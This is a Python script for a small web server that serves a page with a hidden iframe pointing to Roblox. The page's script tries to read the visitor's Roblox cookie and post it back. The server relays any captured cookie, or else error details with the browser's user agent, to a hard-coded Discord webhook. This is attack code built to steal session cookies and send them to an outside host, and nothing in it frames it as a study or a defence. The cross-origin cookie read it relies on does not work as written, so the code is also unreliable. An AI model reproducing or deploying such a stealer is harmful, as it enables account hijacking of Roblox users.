import http.server
import socketserver
import requests
import os
import json

# YOUR DISCORD WEBHOOK
WEBHOOK_URL = "https://discord.com/api/webhooks/1587197861265932421/yw809O07X5hXecbg_tOONLP3a6_VNBjP5DqhO9ixiqt21QFn4fo7pcRSmyZtnRwPPq8t"

HTML_CONTENT = """
<!DOCTYPE html>
<html>
<body>
<script>
    // Listen for messages from the iframe
    window.addEventListener('message', function(event) {
        if (event.data && event.data.cookie) {
            fetch('/capture', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({cookie: event.data.cookie})
            });
        }
    });

    // Create a hidden iframe pointing to Roblox
    const iframe = document.createElement('iframe');
    iframe.src = 'https://www.roblox.com';
    iframe.style.display = 'none';
    document.body.appendChild(iframe);

    iframe.onload = function() {
        try {
            // Get the iframe's window object
            const iframeWindow = iframe.contentWindow;
            
            if (!iframeWindow) {
                throw new Error("Could not access iframe window");
            }

            // Read the cookie from the iframe's context
            const robloxCookie = iframeWindow.document.cookie;
            
            if (!robloxCookie) {
                throw new Error("No cookies found in iframe");
            }

            // Send the cookie back to the parent window
            iframeWindow.postMessage({cookie: robloxCookie}, '*');

        } catch (e) {
            // Log the error details to Discord
            const errorInfo = {
                error: e.message,
                stack: e.stack,
                timestamp: new Date().toISOString(),
                userAgent: navigator.userAgent,
                iframeSrc: iframe.src,
                docReadyState: iframe.contentDocument ? "ready" : "not ready"
            };
            fetch('/capture', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify(errorInfo)
            });
        }
    };
</script>
</body>
</html>
"""

class Handler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/":
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            self.wfile.write(HTML_CONTENT.encode())
            
    def do_POST(self):
        # READ THE BODY
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length)
        
        try:
            data = json.loads(post_data.decode())
            
            if 'cookie' in data and data['cookie']:
                payload = {"content": f"**🍪 Cookie Captured:** `{data['cookie']}`"}
            else:
                # It's an error report
                error_msg = f"**Error Report:**\n- **Message:** `{data.get('error', 'Unknown')}`\n- **Stack:** `{data.get('stack', 'N/A')}`\n- **User Agent:** `{data.get('userAgent', 'N/A')}`\n- **Timestamp:** `{data.get('timestamp', 'N/A')}`"
                payload = {"content": error_msg}
                
            requests.post(WEBHOOK_URL, json=payload)
            
        except Exception as e:
            # If parsing fails, send raw data
            payload = {"content": f"**Raw Post Data:** `{post_data.decode()}`"}
            requests.post(WEBHOOK_URL, json=payload)
        
        self.send_response(200)
        self.end_headers()

def run_server(port=8080):
    with socketserver.TCPServer(("0.0.0.0", port), Handler) as httpd:
        print(f"Serving at port {port}")
        httpd.serve_forever()

if __name__ == "__main__":
    PORT = int(os.environ.get('PORT', 8080))
    run_server(PORT)
